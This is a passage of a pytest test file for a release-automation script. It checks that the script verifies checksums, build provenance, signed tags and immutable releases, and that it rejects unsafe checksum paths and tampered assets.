            destination = Path(argv[argv.index("-D") + 1]) / name
            destination.write_bytes(
                (dest / name).read_bytes() + (b"bad" if corrupt_published else b"")
            )
        return completed(argv)

    def attest(path, **kwargs):
        attestations.append((path.name, kwargs))
        if fail_attestation:
            raise release.ReleaseError("provenance denied")

    monkeypatch.setattr(release, "output", output)
    monkeypatch.setattr(release, "run", run)
    monkeypatch.setattr(release, "find_run", lambda *a, **k: 123)
    monkeypatch.setattr(release, "verify_attestation", attest)
    mock_poll_clock(monkeypatch, release)
    return tarball, checksum, attestations, calls


def test_linux_fetch_verifies_hash_provenance_layout_and_published_bytes(
    monkeypatch, release, cut, tmp_path
):
    tarball, checksum, attestations, calls = fake_linux_run(
        monkeypatch, release, cut, tmp_path
    )
    assert release.fetch_linux(cut, tmp_path, dry_run=False) == [tarball, checksum]
    assert attestations == [
        (p.name, {"source_ref": f"refs/tags/{cut.tag}", "source_digest": "a" * 40})
        for p in (tarball, checksum)
    ]
    downloads = [a for a in calls if a[:3] == ["gh", "release", "download"]]
    assert [a[a.index("--pattern") + 1] for a in downloads] == [
        tarball.name,
        checksum.name,
    ]
    assert all(release.FORK_REPO in a for a in calls)


def test_linux_fetch_ignores_a_red_bottle_job(monkeypatch, release, cut, tmp_path):
    # Independent deliverables: the bottle failing must not block verifying a
    # Linux artifact that built, attested and published.
    tarball, checksum, _, calls = fake_linux_run(
        monkeypatch,
        release,
        cut,
        tmp_path,
        view=run_view_json({"bottle": "failure", "publish-bottle": "skipped"}),
    )
    assert release.fetch_linux(cut, tmp_path, dry_run=False) == [tarball, checksum]
    assert not any(argv[:3] == ["gh", "run", "watch"] for argv in calls)


@pytest.mark.parametrize("job", ["linux-artifact", "publish-linux", "packaging"])
def test_linux_fetch_names_the_red_linux_job(monkeypatch, release, cut, tmp_path, job):
    fake_linux_run(
        monkeypatch, release, cut, tmp_path, view=run_view_json({job: "failure"})
    )
    with pytest.raises(release.ReleaseError, match=f"'{job}' concluded") as raised:
        release.fetch_linux(cut, tmp_path, dry_run=False)
    assert "actions/runs/123" in str(raised.value)


@pytest.mark.parametrize(
    "record", ["../escape", "/absolute", "*.tar.gz", "other.tar.gz", "extra-record"]
)
def test_linux_fetch_refuses_checksum_paths_and_extra_records(
    monkeypatch, release, cut, tmp_path, record
):
    tarball, checksum, _, _ = fake_linux_run(monkeypatch, release, cut, tmp_path)
    if record == "extra-record":
        checksum.write_text(checksum.read_text() + checksum.read_text())
    else:
        checksum.write_text(f"{release.file_sha256(tarball)}  {record}\n")
    with pytest.raises(release.ReleaseError, match="unsafe Linux checksum"):
        release.fetch_linux(cut, tmp_path, dry_run=False)


@pytest.mark.parametrize(
    "failure",
    ["hash", "attestation", "missing-published", "changed-published", "extra-artifact"],
)
def test_linux_fetch_refuses_unverified_or_unpublished_media(
    monkeypatch, release, cut, tmp_path, failure
):
    tarball, _, _, _ = fake_linux_run(
        monkeypatch,
        release,
        cut,
        tmp_path,
        published=[] if failure == "missing-published" else None,
        corrupt_published=failure == "changed-published",
        fail_attestation=failure == "attestation",
    )
    if failure == "hash":
        tarball.write_bytes(b"not the recorded archive")
    elif failure == "extra-artifact":
        (tmp_path / "extra").write_text("unexpected")
    expected = {
        "hash": "checksum mismatch",
        "attestation": "provenance denied",
        "missing-published": "missing or duplicated",
        "changed-published": "differs from CI",
        "extra-artifact": "exactly the tarball",
    }[failure]
    with pytest.raises(release.ReleaseError, match=expected):
        release.fetch_linux(cut, tmp_path, dry_run=False)


@pytest.mark.parametrize("flags", [[], ["--skip-homebrew"], ["--build-from-source"]])
def test_linux_verification_is_required_independently_of_homebrew(
    monkeypatch, release, cut, flags
):
    _published(monkeypatch, release)
    seen = []
    monkeypatch.setattr(release, "fetch_linux", lambda *a, **k: seen.append("linux"))
    monkeypatch.setattr(release, "brew_install_and_test", lambda **k: "/prefix")
    release.main(["--version", cut.version, "--dry-run", "--skip-tests", *flags])
    assert seen == ["linux"]


def test_linux_artifact_script_builds_media_for_the_current_upstream_base(tmp_path):
    # The script runs only inside a tag build, so a version-shape check left on
    # an old base failed every release of a re-based fork (it pinned 0.19.1
    # after the base moved to 0.21.1) with nothing exercising it beforehand.
    base = load_release().UPSTREAM_VERSION
    binary = Path("/bin/true")  # Small native ELF fixture on Linux.
    script = ROOT / "packaging" / "build-linux-artifact.sh"
    out = tmp_path / "out"

    def build(version: str) -> subprocess.CompletedProcess:
        return subprocess.run(
            ["bash", str(script), str(binary), version, "1700000000", str(out)],
            check=False,
            cwd=ROOT,
            capture_output=True,
            text=True,
        )

    # This checkout's script builds new tags, so its output is the .11+ layout.
    ok = build(f"{base}-sudo.11")
    if sys.platform != "linux" or os.uname().machine != "x86_64":
        assert ok.returncode != 0
        assert "requires an x86_64 Linux build host" in ok.stderr
        assert not out.exists()
        return
    assert ok.returncode == 0, ok.stderr
    tarball = out / f"sudo-secretspec-{base}-sudo.11-x86_64-unknown-linux-gnu.tar.gz"
    release = load_release()
    release.validate_linux_media(release.parse_release(f"{base}-sudo.11"), tarball)
    with tarfile.open(tarball) as tar:
        names = tar.getnames()
    top = tarball.name.removesuffix(".tar.gz")
    assert f"{top}/libexec/sudo-secretspec" in names
    assert f"{top}/share/sudo-secretspec/AI-GUIDANCE.md" in names
    assert (out / f"{tarball.name}.sha256").is_file()
    for bad in (f"{base}-sudo.0", f"{base}-sudo.01", f"{base}", "0.21.1-djbclark.1"):
        assert build(bad).returncode != 0, bad
    binary = tmp_path / "wrong-architecture"
    header = bytearray(Path("/bin/true").read_bytes())
    header[18:20] = (183).to_bytes(2, "little")  # ELF e_machine = EM_AARCH64.
    binary.write_bytes(header)
    rejected = build(f"{base}-sudo.11")
    assert rejected.returncode != 0
    assert "broker binary must be an x86_64 ELF" in rejected.stderr


def push_tag_blocks(text):
    """The `tags:` blocks under a workflow's `push:` trigger, as raw text.

    PyYAML is not installed in the `packaging` job (it installs pytest and ruff
    only), so this reads indentation instead of parsing. It only has to find
    `push:` -> `tags:` and the lines nested under it.
    """
    lines = text.splitlines()
    blocks = []

    def indent(line):
        return len(line) - len(line.lstrip())

    for i, line in enumerate(lines):
        if line.strip() != "push:":
            continue
        push_indent = indent(line)
        j = i + 1
        while j < len(lines) and (
            not lines[j].strip() or indent(lines[j]) > push_indent
        ):
            if lines[j].strip().startswith("tags:"):
                tags_indent = indent(lines[j])
                block = [lines[j]]
                j += 1
                while j < len(lines) and (
                    not lines[j].strip() or indent(lines[j]) > tags_indent
                ):
                    block.append(lines[j])
                    j += 1
                blocks.append("\n".join(block))
                continue
            j += 1
    return blocks


def test_every_other_workflow_with_a_tag_trigger_excludes_sudo_tags():
    # A `v*-sudo.N` tag matches `v**`. Review 2 (2026-10-30) found upstream's
    # jvm-package.yml (publishes to Maven) and elixir-package.yml would have
    # fired on this fork's tags. Downstream release jobs deliberately separate
    # the existing bottle / installer media from the native Debian packages.
    workflows = sorted((ROOT / ".github" / "workflows").glob("*.yml"))
    deb = ROOT / ".github/workflows/sudo-deb.yml"
    assert push_tag_blocks(deb.read_text()) == ["    tags: ['v*-sudo.*']"]
    own = {"sudo-release.yml", deb.name, "linux-ci.yml", "agent-ci.yml"}
    if all(path.name in own for path in workflows):
        # `scripts/github-ci-run` deletes every other workflow from a
        # `ci/run/*` overlay when PyYAML is absent (it is under `bg`), so there
        # is nothing to check there; a push to `sudo-main` runs the real tree.
        pytest.skip("workflows were stripped by the CI overlay")
    tagged = {}
    for path in workflows:
        if path.name in own:
            continue
        blocks = push_tag_blocks(path.read_text(encoding="utf-8"))
        if blocks:
            tagged[path.name] = blocks
    assert tagged, "found no tag-triggered workflow; the parser is broken"
    missing = [
        name
        for name, blocks in tagged.items()
        if not all(re.search(r"""['"]!v\*-sudo\.\*['"]""", block) for block in blocks)
    ]
    assert not missing, f"tag trigger without '!v*-sudo.*': {missing}"


def test_the_sudo_tag_exclusion_check_sees_a_workflow_that_lacks_it():
    bad = "on:\n  push:\n    tags:\n      - v**\njobs: {}\n"
    good = 'on:\n  push:\n    tags: ["v**", "!v*-sudo.*"]\n    branches: [main]\n'
    assert push_tag_blocks(bad) == ["    tags:\n      - v**"]
    assert "!v*-sudo.*" in push_tag_blocks(good)[0]
    assert push_tag_blocks("on:\n  push:\n    branches: [main]\n") == []


@pytest.mark.parametrize("first", ["timeout", "red"])
def test_watch_run_recovers_without_dropping_the_gate(monkeypatch, release, first):
    calls = []
    clock = [0.0]

    def sleep(seconds):
        clock[0] += seconds

    monkeypatch.setattr(
        release, "time", types.SimpleNamespace(sleep=sleep, monotonic=lambda: clock[0])
    )

    def fake_run(argv, **kwargs):
        calls.append(kwargs["timeout"])
        if len(calls) == 1:
            if first == "timeout":
                raise subprocess.TimeoutExpired(argv, kwargs["timeout"])
            return subprocess.CompletedProcess(argv, 1)
        return completed(argv)

    monkeypatch.setattr(release, "run", fake_run)
    assert release.watch_run(5, "CI did not pass").endswith("/5")
    assert len(calls) == 2
    assert clock[0] == release.CI_JOB_POLL_SECONDS


@pytest.mark.parametrize("watch", ["run", "jobs"])
def test_wait_timeout_compares_build_paths_without_starting_them(
    monkeypatch, release, watch
):
    seen, sleeps = fake_jobs_run(
        monkeypatch, release, run_view_json({"packaging": None}, status="queued")
    )
    if watch == "run":

        def timeout(argv, **kwargs):
            seen.append(argv)
            raise subprocess.TimeoutExpired(argv, kwargs["timeout"])

        monkeypatch.setattr(release, "run", timeout)
    with pytest.raises(release.ReleaseError) as raised:
        if watch == "run":
            release.watch_run(5, "no good", timeout_s=100)
        else:
            release.watch_jobs(5, release.LINUX_JOBS, "no good", timeout_s=100)
    message = str(raised.value)
    for expected in (
        "Next action",
        "warp-macos-26-arm64-6x",
        "bg",
        "RESUME RULES",
        "bottle/linkage",
        "No fallback has been started",
        "/actions/runs/5",
    ):
        assert expected in message
    assert sleeps
    assert all(argv[:2] == ["gh", "run"] for argv in seen)


def test_watch_jobs_can_recover_during_extra_wait(monkeypatch, release):
    monkeypatch.setattr(release, "CI_RECOVERY_SECONDS", 120)
    seen, sleeps = fake_jobs_run(
        monkeypatch,
        release,
        run_view_json({"packaging": None}, status="queued"),
        run_view_json({"packaging": None}, status="queued"),
        run_view_json(),
    )
    assert release.watch_jobs(5, release.LINUX_JOBS, "no good", timeout_s=30).endswith(
        "/5"
    )
    assert sum(sleeps) > 30
    assert len(seen) == 3


def test_sync_tap_installs_matching_executable_command(
    monkeypatch, release, cut, tmp_path
):
    (tmp_path / ".git").mkdir()
    commands = []
    tagged = b"#!/bin/sh\n# version from the tag\r\n"

    def git_output(argv, **kwargs):
        if argv[:2] == ["git", "ls-tree"]:
            assert argv[2] == cut.tag
            return f"100755 blob {'1' * 40}\t{release.INSTALLER_REL}"
        return ""

    def git_run(argv, **kwargs):
        commands.append(argv)
        return completed(argv)

    def git_blob(argv, *, cwd, timeout=None):
        assert argv == ["git", "cat-file", "blob", "1" * 40]
        assert cwd == release.ROOT
        assert timeout is not None and timeout > 0
        return tagged

    monkeypatch.setattr(release.subprocess, "check_output", git_blob)
    monkeypatch.setattr(release, "output", git_output)
    monkeypatch.setattr(release, "run", git_run)
    release.sync_tap(cut, tmp_path, dry_run=False)
    command = tmp_path / release.TAP_INSTALLER_REL
    assert command.read_bytes() == tagged
    assert command.stat().st_mode & 0o111 == 0o111
    assert (
        tmp_path / release.TAP_FORMULA_REL
    ).read_bytes() == release.FORMULA.read_bytes()
    assert [
        "git",
        "add",
        str(release.TAP_FORMULA_REL),
        str(release.TAP_INSTALLER_REL),
    ] in commands


def test_preflight_accepts_openpgp_signing_without_allowed_signers(
    monkeypatch, release
):
    outputs = {
        **PREFLIGHT_GIT_OUTPUTS,
        ("git", "config", "--get", "user.signingkey"): "ABCD1234EFGH5678\n",
        ("git", "config", "--get", "gpg.format"): "",
        ("git", "config", "--get", "gpg.ssh.allowedSignersFile"): "",
        (
            "gh",
            "repo",
            "view",
            "frdminc/sudo-secretspec",
            "--json",
            "nameWithOwner,parent,defaultBranchRef",
        ): json.dumps(
            {
                "nameWithOwner": "frdminc/sudo-secretspec",
                "parent": {"nameWithOwner": "cachix/secretspec"},
                "defaultBranchRef": {"name": "sudo-main"},
            }
        ),
    }
    monkeypatch.setattr(
        release,
        "run",
        lambda argv, **kwargs: completed(argv, outputs.get(tuple(argv), "")),
    )
    release.preflight(workspace_release(release), allow_dirty=False)


@pytest.mark.parametrize(
    ("overrides", "pattern"),
    [
        ({("git", "config", "--get", "user.signingkey"): ""}, "user.signingkey"),
        (
            {("git", "config", "--get", "gpg.format"): "x509\n"},
            "unsupported git gpg.format",
        ),
        (
            {("git", "config", "--get", "gpg.ssh.allowedSignersFile"): ""},
            "allowedSignersFile is not configured",
        ),
        (
            {
                (
                    "git",
                    "config",
                    "--get",
                    "gpg.ssh.allowedSignersFile",
                ): "/nonexistent/allowed_signers\n"
            },
            "allowedSignersFile does not exist",
        ),
    ],
    ids=["no_key", "bad_format", "no_allowed_signers", "missing_allowed_signers_file"],
)
def test_preflight_refuses_missing_or_invalid_signing_config(
    monkeypatch, release, overrides, pattern
):
    outputs = {
        **PREFLIGHT_GIT_OUTPUTS,
        **overrides,
        (
            "gh",
            "repo",
            "view",
            "frdminc/sudo-secretspec",
            "--json",
            "nameWithOwner,parent,defaultBranchRef",
        ): json.dumps(
            {
                "nameWithOwner": "frdminc/sudo-secretspec",
                "parent": {"nameWithOwner": "cachix/secretspec"},
                "defaultBranchRef": {"name": "sudo-main"},
            }
        ),
    }
    monkeypatch.setattr(
        release,
        "run",
        lambda argv, **kwargs: completed(argv, outputs.get(tuple(argv), "")),
    )
    with pytest.raises(release.ReleaseError, match=pattern):
        release.preflight(workspace_release(release), allow_dirty=False)


def test_preflight_refuses_when_immutable_releases_are_disabled(monkeypatch, release):
    outputs = {
        **PREFLIGHT_GIT_OUTPUTS,
        (
            "gh",
            "repo",
            "view",
            "frdminc/sudo-secretspec",
            "--json",
            "nameWithOwner,parent,defaultBranchRef",
        ): json.dumps(
            {
                "nameWithOwner": "frdminc/sudo-secretspec",
                "parent": {"nameWithOwner": "cachix/secretspec"},
                "defaultBranchRef": {"name": "sudo-main"},
            }
        ),
        (
            "gh",
            "api",
            "repos/frdminc/sudo-secretspec/immutable-releases",
        ): json.dumps({"enabled": False, "enforced_by_owner": False}),
    }
    monkeypatch.setattr(
        release,
        "run",
        lambda argv, **kwargs: completed(argv, outputs.get(tuple(argv), "")),
    )
    with pytest.raises(
        release.ReleaseError, match="immutable releases are not enabled"
    ):
        release.preflight(workspace_release(release), allow_dirty=False)


def test_create_tag_and_release_signs_verifies_and_creates_draft(
    monkeypatch, release, cut
):
    calls = []
    state = release.CleanupState()
    monkeypatch.setattr(release, "output", lambda argv, **kwargs: "")
    monkeypatch.setattr(
        release, "run", lambda argv, **kwargs: calls.append(argv) or completed(argv)
    )
    release.create_tag_and_release(cut, "notes", state, dry_run=False)
    assert calls[0] == ["git", "tag", "-s", cut.tag, "-m", cut.title]
    assert calls[1] == ["git", "verify-tag", cut.tag]
    assert calls[2] == ["git", "push", "origin", cut.tag]
    assert calls[3][:6] == [
        "gh",
        "release",
        "create",
        cut.tag,
        "--draft",
        "--verify-tag",
    ]
    assert state.tag_created is True
    assert state.tag_pushed is True
    assert state.release_created is True


def test_create_tag_and_release_deletes_unpushed_tag_if_local_verify_fails(
    monkeypatch, release, cut
):
    calls = []
    state = release.CleanupState()
    monkeypatch.setattr(release, "output", lambda argv, **kwargs: "")

    def fake_run(argv, **kwargs):
        calls.append(argv)
        if argv == ["git", "verify-tag", cut.tag]:
            raise subprocess.CalledProcessError(
                1, argv, stderr="error: bad SSH signature\n"
            )
        return completed(argv)

    monkeypatch.setattr(release, "run", fake_run)
    with pytest.raises(release.ReleaseError, match="local tag signature verification"):
        release.create_tag_and_release(cut, "notes", state, dry_run=False)
    assert ["git", "tag", "-d", cut.tag] in calls
    assert not any(argv[:2] == ["git", "push"] for argv in calls)
    assert state.tag_created is False
    assert state.tag_pushed is False
    assert state.release_created is False


@pytest.mark.parametrize(
    "marker",
    ["-----BEGIN SSH SIGNATURE-----", "-----BEGIN PGP SIGNATURE-----"],
    ids=["ssh", "pgp"],
)
def test_verify_signed_tag_data_accepts_ssh_and_pgp_signatures(release, cut, marker):
    tag_sha = "a" * 40
    commit_sha = "b" * 40
    release.verify_signed_tag_data(
        f"object {commit_sha}\ntype commit\ntag {cut.tag}\n\n{cut.title}\n{marker}\n",
        expected_tag=cut.tag,
        expected_commit=commit_sha,
        local_tag_sha=tag_sha,
        ref_data={
            "ref": f"refs/tags/{cut.tag}",
            "object": {"type": "tag", "sha": tag_sha},
        },
        tag_data={
            "sha": tag_sha,
            "tag": cut.tag,
            "object": {"type": "commit", "sha": commit_sha},
            "verification": {
                "verified": True,
                "reason": "valid",
                "signature": f"{marker}\n...",
            },
        },
    )


@pytest.mark.parametrize(
    ("case", "pattern"),
    [
        ("unsigned_payload", "carries no SSH or PGP signature"),
        ("ref_list", "remote tag ref mismatch"),
        ("lightweight_ref", "not the expected annotated tag"),
        ("sha_mismatch", "not the expected annotated tag"),
        ("tag_meta_sha_mismatch", "GitHub tag metadata mismatch"),
        ("tag_name_mismatch", "GitHub tag metadata mismatch"),
        ("commit_mismatch", "expected commit"),
        ("unverified", "not verified as SSH/PGP by GitHub"),
        ("bad_reason", "not verified as SSH/PGP by GitHub"),
        ("non_ssh_pgp_signature", "not verified as SSH/PGP by GitHub"),
    ],
)
def test_verify_signed_tag_data_refuses_unsigned_or_mismatched_tags(
    release, cut, case, pattern
):
    tag_sha = "a" * 40
    commit_sha = "b" * 40
    payload = f"object {commit_sha}\n-----BEGIN SSH SIGNATURE-----\n"
    ref_data: object = {
        "ref": f"refs/tags/{cut.tag}",
        "object": {"type": "tag", "sha": tag_sha},
    }
    tag_data = {
        "sha": tag_sha,
        "tag": cut.tag,
        "object": {"type": "commit", "sha": commit_sha},
        "verification": {
            "verified": True,
            "reason": "valid",
            "signature": "-----BEGIN SSH SIGNATURE-----\n...",
        },
    }
    if case == "unsigned_payload":
        payload = f"object {commit_sha}\nno signature here\n"
    elif case == "ref_list":
        ref_data = [{"ref": f"refs/tags/{cut.tag}-other"}]
    elif case == "lightweight_ref":
        ref_data["object"] = {"type": "commit", "sha": commit_sha}
    elif case == "sha_mismatch":
        ref_data["object"]["sha"] = "c" * 40
    elif case == "tag_meta_sha_mismatch":
        tag_data["sha"] = "c" * 40
    elif case == "tag_name_mismatch":
        tag_data["tag"] = "v0.21.1-sudo.999"
    elif case == "commit_mismatch":
        tag_data["object"]["sha"] = "d" * 40
    elif case == "unverified":
        tag_data["verification"] = {
            "verified": False,
            "reason": "unsigned",
            "signature": None,
        }
    elif case == "bad_reason":
        tag_data["verification"] = {
            "verified": True,
            "reason": "unknown_key",
            "signature": "-----BEGIN SSH SIGNATURE-----\n...",
        }
    elif case == "non_ssh_pgp_signature":
        tag_data["verification"] = {
            "verified": True,
            "reason": "valid",
            "signature": "-----BEGIN SIGNED MESSAGE-----\n...",
        }
    with pytest.raises(release.ReleaseError, match=pattern):
        release.verify_signed_tag_data(
            payload,
            expected_tag=cut.tag,
            expected_commit=commit_sha,
            local_tag_sha=tag_sha,
            ref_data=ref_data,
            tag_data=tag_data,
        )


def test_verify_ci_signed_tag_checks_git_and_github_api(monkeypatch, release, cut):
    tag_sha = "a" * 40
    commit_sha = "b" * 40
    outputs = {
        ("git", "cat-file", "-t", f"refs/tags/{cut.tag}"): "tag",
        ("git", "rev-parse", f"refs/tags/{cut.tag}"): tag_sha,
        ("git", "rev-parse", f"refs/tags/{cut.tag}^{{commit}}"): commit_sha,
        ("git", "cat-file", "-p", f"refs/tags/{cut.tag}"): (
            f"object {commit_sha}\n-----BEGIN SSH SIGNATURE-----\n"
        ),
        ("gh", "api", f"repos/{release.FORK_REPO}/git/ref/tags/{cut.tag}"): json.dumps(
            {
                "ref": f"refs/tags/{cut.tag}",
                "object": {"type": "tag", "sha": tag_sha},
            }
        ),
        ("gh", "api", f"repos/{release.FORK_REPO}/git/tags/{tag_sha}"): json.dumps(
            {
                "sha": tag_sha,
                "tag": cut.tag,
                "object": {"type": "commit", "sha": commit_sha},
                "verification": {
                    "verified": True,
                    "reason": "valid",
                    "signature": "-----BEGIN SSH SIGNATURE-----\n...",
                },
            }
        ),
    }
    monkeypatch.setattr(release, "output", lambda argv, **kwargs: outputs[tuple(argv)])
    release.verify_ci_signed_tag(release.FORK_REPO, cut.tag, commit_sha)

    outputs[("git", "cat-file", "-t", f"refs/tags/{cut.tag}")] = "commit"
    with pytest.raises(release.ReleaseError, match="expected a signed annotated tag"):
        release.verify_ci_signed_tag(release.FORK_REPO, cut.tag, commit_sha)


@pytest.mark.parametrize(
    ("failure", "pattern"),
    [
        ("lightweight_tag", "not the expected annotated tag"),
        ("swapped_remote_tag_sha", "not the expected annotated tag"),
        ("swapped_commit_sha", "expected commit"),
        ("ref_list_response", "returned no valid tag object SHA"),
        ("unverified_tag", "not verified as SSH/PGP by GitHub"),
        ("draft_release", "release readback mismatch"),
        ("mutable_release", "release readback mismatch"),
    ],
)
def test_verify_readback_refuses_unverified_tag_or_mutable_release(
    monkeypatch, release, cut, failure, pattern
):
    tag_sha = "a" * 40
    commit_sha = "b" * 40
    remote_tag_sha = "c" * 40 if failure == "swapped_remote_tag_sha" else tag_sha
    remote_commit = "d" * 40 if failure == "swapped_commit_sha" else commit_sha

    def fake_run(argv, **kwargs):
        if argv == ["git", "cat-file", "-t", f"refs/tags/{cut.tag}"]:
            return completed(argv, "tag\n")
        if argv == ["git", "rev-parse", f"refs/tags/{cut.tag}"]:
            return completed(argv, f"{tag_sha}\n")
        if argv == ["git", "rev-parse", f"refs/tags/{cut.tag}^{{commit}}"]:
            return completed(argv, f"{commit_sha}\n")
        if argv == ["git", "cat-file", "-p", f"refs/tags/{cut.tag}"]:
            return completed(
                argv, f"object {commit_sha}\n-----BEGIN SSH SIGNATURE-----\n"
            )
        if argv[:3] == ["gh", "repo", "view"]:
            return completed(
                argv,
                json.dumps(
                    {
                        "nameWithOwner": release.FORK_REPO,
                        "parent": {"nameWithOwner": release.UPSTREAM_REPO},
                    }
                ),
            )
        if argv[:3] == [
            "gh",
            "api",
            f"repos/{release.FORK_REPO}/git/ref/tags/{cut.tag}",
        ]:
            if failure == "ref_list_response":
                return completed(argv, json.dumps([{"ref": f"refs/tags/{cut.tag}.1"}]))
            obj = (
                {"type": "commit", "sha": commit_sha}
                if failure == "lightweight_tag"
                else {"type": "tag", "sha": remote_tag_sha}
            )
            return completed(
                argv, json.dumps({"ref": f"refs/tags/{cut.tag}", "object": obj})
            )
        if argv[:2] == ["gh", "api"] and "/git/tags/" in argv[2]:
            verification = (
                {"verified": False, "reason": "unsigned", "signature": None}
                if failure == "unverified_tag"
                else {
                    "verified": True,
                    "reason": "valid",
                    "signature": "-----BEGIN SSH SIGNATURE-----\n...",
                }
            )
            return completed(
                argv,
                json.dumps(
                    {
                        "sha": remote_tag_sha,
                        "tag": cut.tag,
                        "object": {"type": "commit", "sha": remote_commit},
                        "verification": verification,
                    }
                ),
            )
        if argv[:3] == ["gh", "release", "view"]:
            return completed(
                argv,
                json.dumps(
                    {
                        "tagName": cut.tag,
                        "name": cut.title,
                        "isDraft": failure == "draft_release",
                        "isImmutable": failure != "mutable_release",
                    }
                ),
            )
        if argv[-1:] == ["--version"]:
            return completed(argv, f"secretspec {cut.version}\n")
        return completed(argv)

    monkeypatch.setattr(release, "run", fake_run)
    with pytest.raises(release.ReleaseError, match=pattern):
        release.verify_readback(cut, "/opt/homebrew/opt/sudo-secretspec")


def test_a_draft_phase_failure_names_draft_resume_hint(monkeypatch, release, cut):
    """Failures while the Release is still an unpublished draft must direct
    recovery to the 'no formula commit yet' rule and `--draft=false`, never
    claim the Release is already published."""
    _published(monkeypatch, release, release_created=True, release_published=False)
    monkeypatch.setattr(
        release,
        "wait_for_deb_publish",
        lambda *a, **k: (_ for _ in ()).throw(
            release.ReleaseError("the Debian package release run did not pass")
        ),
    )
    with pytest.raises(release.ReleaseError) as caught:
        release.main(["--version", cut.version, "--skip-tests"])
    message = str(caught.value)
    assert release.RESUME_DRAFT_HINT in message
    assert "--draft=false" in message
    assert release.RESUME_BY_HAND_HINT not in message
    assert release.RESUME_TAG_ONLY_HINT not in message


def test_wait_for_deb_publish_verifies_jobs_and_expected_assets(
    monkeypatch, release, cut
):
    commit_sha = "b" * 40
    expected = release.deb_asset_names(cut)
    assert len(expected) == 4
    expected_digests = {
        name: f"sha256:{str(i) * 64}" for i, name in enumerate(expected)
    }
    watched = []

    def fake_output(argv, **kwargs):
        if argv == ["git", "rev-parse", f"{cut.tag}^{{commit}}"]:
            return commit_sha
        if argv[:3] == ["gh", "release", "view"]:
            return json.dumps(
                {
                    "assets": [
                        {"name": name, "digest": expected_digests[name]}
                        for name in expected
                    ]
                }
            )
        raise AssertionError(argv)

    def fake_find_run(branch, sha, *, workflow=None):
        assert (branch, sha, workflow) == (cut.tag, commit_sha, release.DEB_WORKFLOW)
        return 42

    monkeypatch.setattr(release, "output", fake_output)
    monkeypatch.setattr(release, "find_run", fake_find_run)
    monkeypatch.setattr(
        release,
        "watch_jobs",
        lambda run_id, jobs, failure, **kwargs: watched.append((run_id, jobs)) or "url",
    )
    digests = release.wait_for_deb_publish(cut, dry_run=False)
    assert watched == [(42, release.DEB_JOBS)]
    assert digests == expected_digests

    monkeypatch.setattr(
        release,
        "output",
        lambda argv, **kwargs: (
            commit_sha
            if argv[0] == "git"
            else json.dumps(
                {
                    "assets": [
                        {"name": expected[0], "digest": expected_digests[expected[0]]}
                    ]
                }
            )
        ),
    )
    with pytest.raises(release.ReleaseError, match="Debian assets missing"):
        release.wait_for_deb_publish(cut, dry_run=False)


def test_verify_published_deb_assets_refuses_draft_to_published_digest_change(
    monkeypatch, release, cut
):
    expected = release.deb_asset_names(cut)
    draft_digests = {name: f"sha256:{str(i) * 64}" for i, name in enumerate(expected)}
    tampered = {**draft_digests, expected[0]: f"sha256:{'f' * 64}"}

    monkeypatch.setattr(
        release,
        "output",
        lambda argv, **kwargs: json.dumps(
            {"assets": [{"name": n, "digest": draft_digests[n]} for n in expected]}
        ),
    )
    release.verify_published_deb_assets(cut, draft_digests, dry_run=False)

    monkeypatch.setattr(
        release,
        "output",
        lambda argv, **kwargs: json.dumps(
            {"assets": [{"name": n, "digest": tampered[n]} for n in expected]}
        ),
    )
    with pytest.raises(
        release.ReleaseError, match="changed between draft verification"
    ):
        release.verify_published_deb_assets(cut, draft_digests, dry_run=False)


def test_verify_published_linux_assets_refuses_post_publish_tampering(
    monkeypatch, release, cut
):
    name = release.linux_asset_name(cut)
    names = [name, f"{name}.sha256"]
    good_bytes = {name: b"tarball-bytes", f"{name}.sha256": b"checksum-bytes"}
    expected_digests = {
        n: hashlib.sha256(data).hexdigest() for n, data in good_bytes.items()
    }
    served = dict(good_bytes)

    def fake_output(argv, **kwargs):
        assert argv[:3] == ["gh", "release", "view"]
        return json.dumps({"assets": [{"name": n} for n in names]})

    def fake_run(argv, **kwargs):
        assert argv[:3] == ["gh", "release", "download"]
        asset_name = argv[argv.index("--pattern") + 1]
        dest = Path(argv[argv.index("-D") + 1])
        (dest / asset_name).write_bytes(served[asset_name])
        return completed(argv)

    monkeypatch.setattr(release, "output", fake_output)
    monkeypatch.setattr(release, "run", fake_run)
    release.verify_published_linux_assets(cut, expected_digests, dry_run=False)

    served[name] = b"tampered-after-draft-check"
    with pytest.raises(release.ReleaseError, match="immutable Linux asset differs"):
        release.verify_published_linux_assets(cut, expected_digests, dry_run=False)


@pytest.mark.parametrize("flags", [[], ["--build-from-source"], ["--skip-homebrew"]])
def test_publish_release_runs_after_asset_workflows_and_before_tap_sync(
    monkeypatch, release, cut, flags
):
    seen = []

    def fake_create(_release, _notes, state, *, dry_run):
        seen.append("create-draft")
        state.tag_pushed = True
        state.release_created = True

    def fake_publish(_release, state, *, dry_run):
        seen.append("publish-immutable")
        state.release_published = True

    monkeypatch.setattr(release, "preflight", lambda _release, **kwargs: None)
    monkeypatch.setattr(release, "create_tag_and_release", fake_create)
    monkeypatch.setattr(
        release, "fetch_linux", lambda *a, **k: seen.append("linux") or []
    )
    monkeypatch.setattr(
        release, "wait_for_deb_publish", lambda *a, **k: seen.append("deb") or {}
    )
    monkeypatch.setattr(
        release, "wait_for_bottle_publish", lambda *a, **k: seen.append("bottle-wait")
    )
    monkeypatch.setattr(
        release, "fetch_bottle", lambda *a, **k: seen.append("bottle") or []
    )
    monkeypatch.setattr(release, "publish_release", fake_publish)
    monkeypatch.setattr(
        release,
        "verify_published_linux_assets",
        lambda *a, **k: seen.append("linux-locked"),
    )
    monkeypatch.setattr(
        release,
        "verify_published_deb_assets",
        lambda *a, **k: seen.append("deb-locked"),
    )
    monkeypatch.setattr(
        release, "update_formula_commit", lambda *a, **k: seen.append("formula")
    )
    monkeypatch.setattr(release, "sync_tap", lambda *a, **k: seen.append("tap"))
    monkeypatch.setattr(release, "merge_bottle", lambda *a, **k: seen.append("merge"))
    monkeypatch.setattr(release, "brew_refresh", lambda *a, **k: Path("/tap"))
    monkeypatch.setattr(release, "write_tagged_installer", lambda *a, **k: None)
    monkeypatch.setattr(release, "brew_install_and_test", lambda **k: "/prefix")
    monkeypatch.setattr(
        release, "verify_readback", lambda *a, **k: seen.append("readback")
    )
    monkeypatch.setattr(
        release, "verify_remote_tag_signature", lambda *a, **k: seen.append("sig-check")
    )
    monkeypatch.setattr(
        release,
        "verify_published_release",
        lambda *a, **k: seen.append("immutable-check"),
    )

    assert release.main(["--version", cut.version, "--skip-tests", *flags]) == 0
    if flags == []:
        assert seen == [
            "create-draft",
            "linux",
            "deb",
            "bottle",
            "publish-immutable",
            "linux-locked",
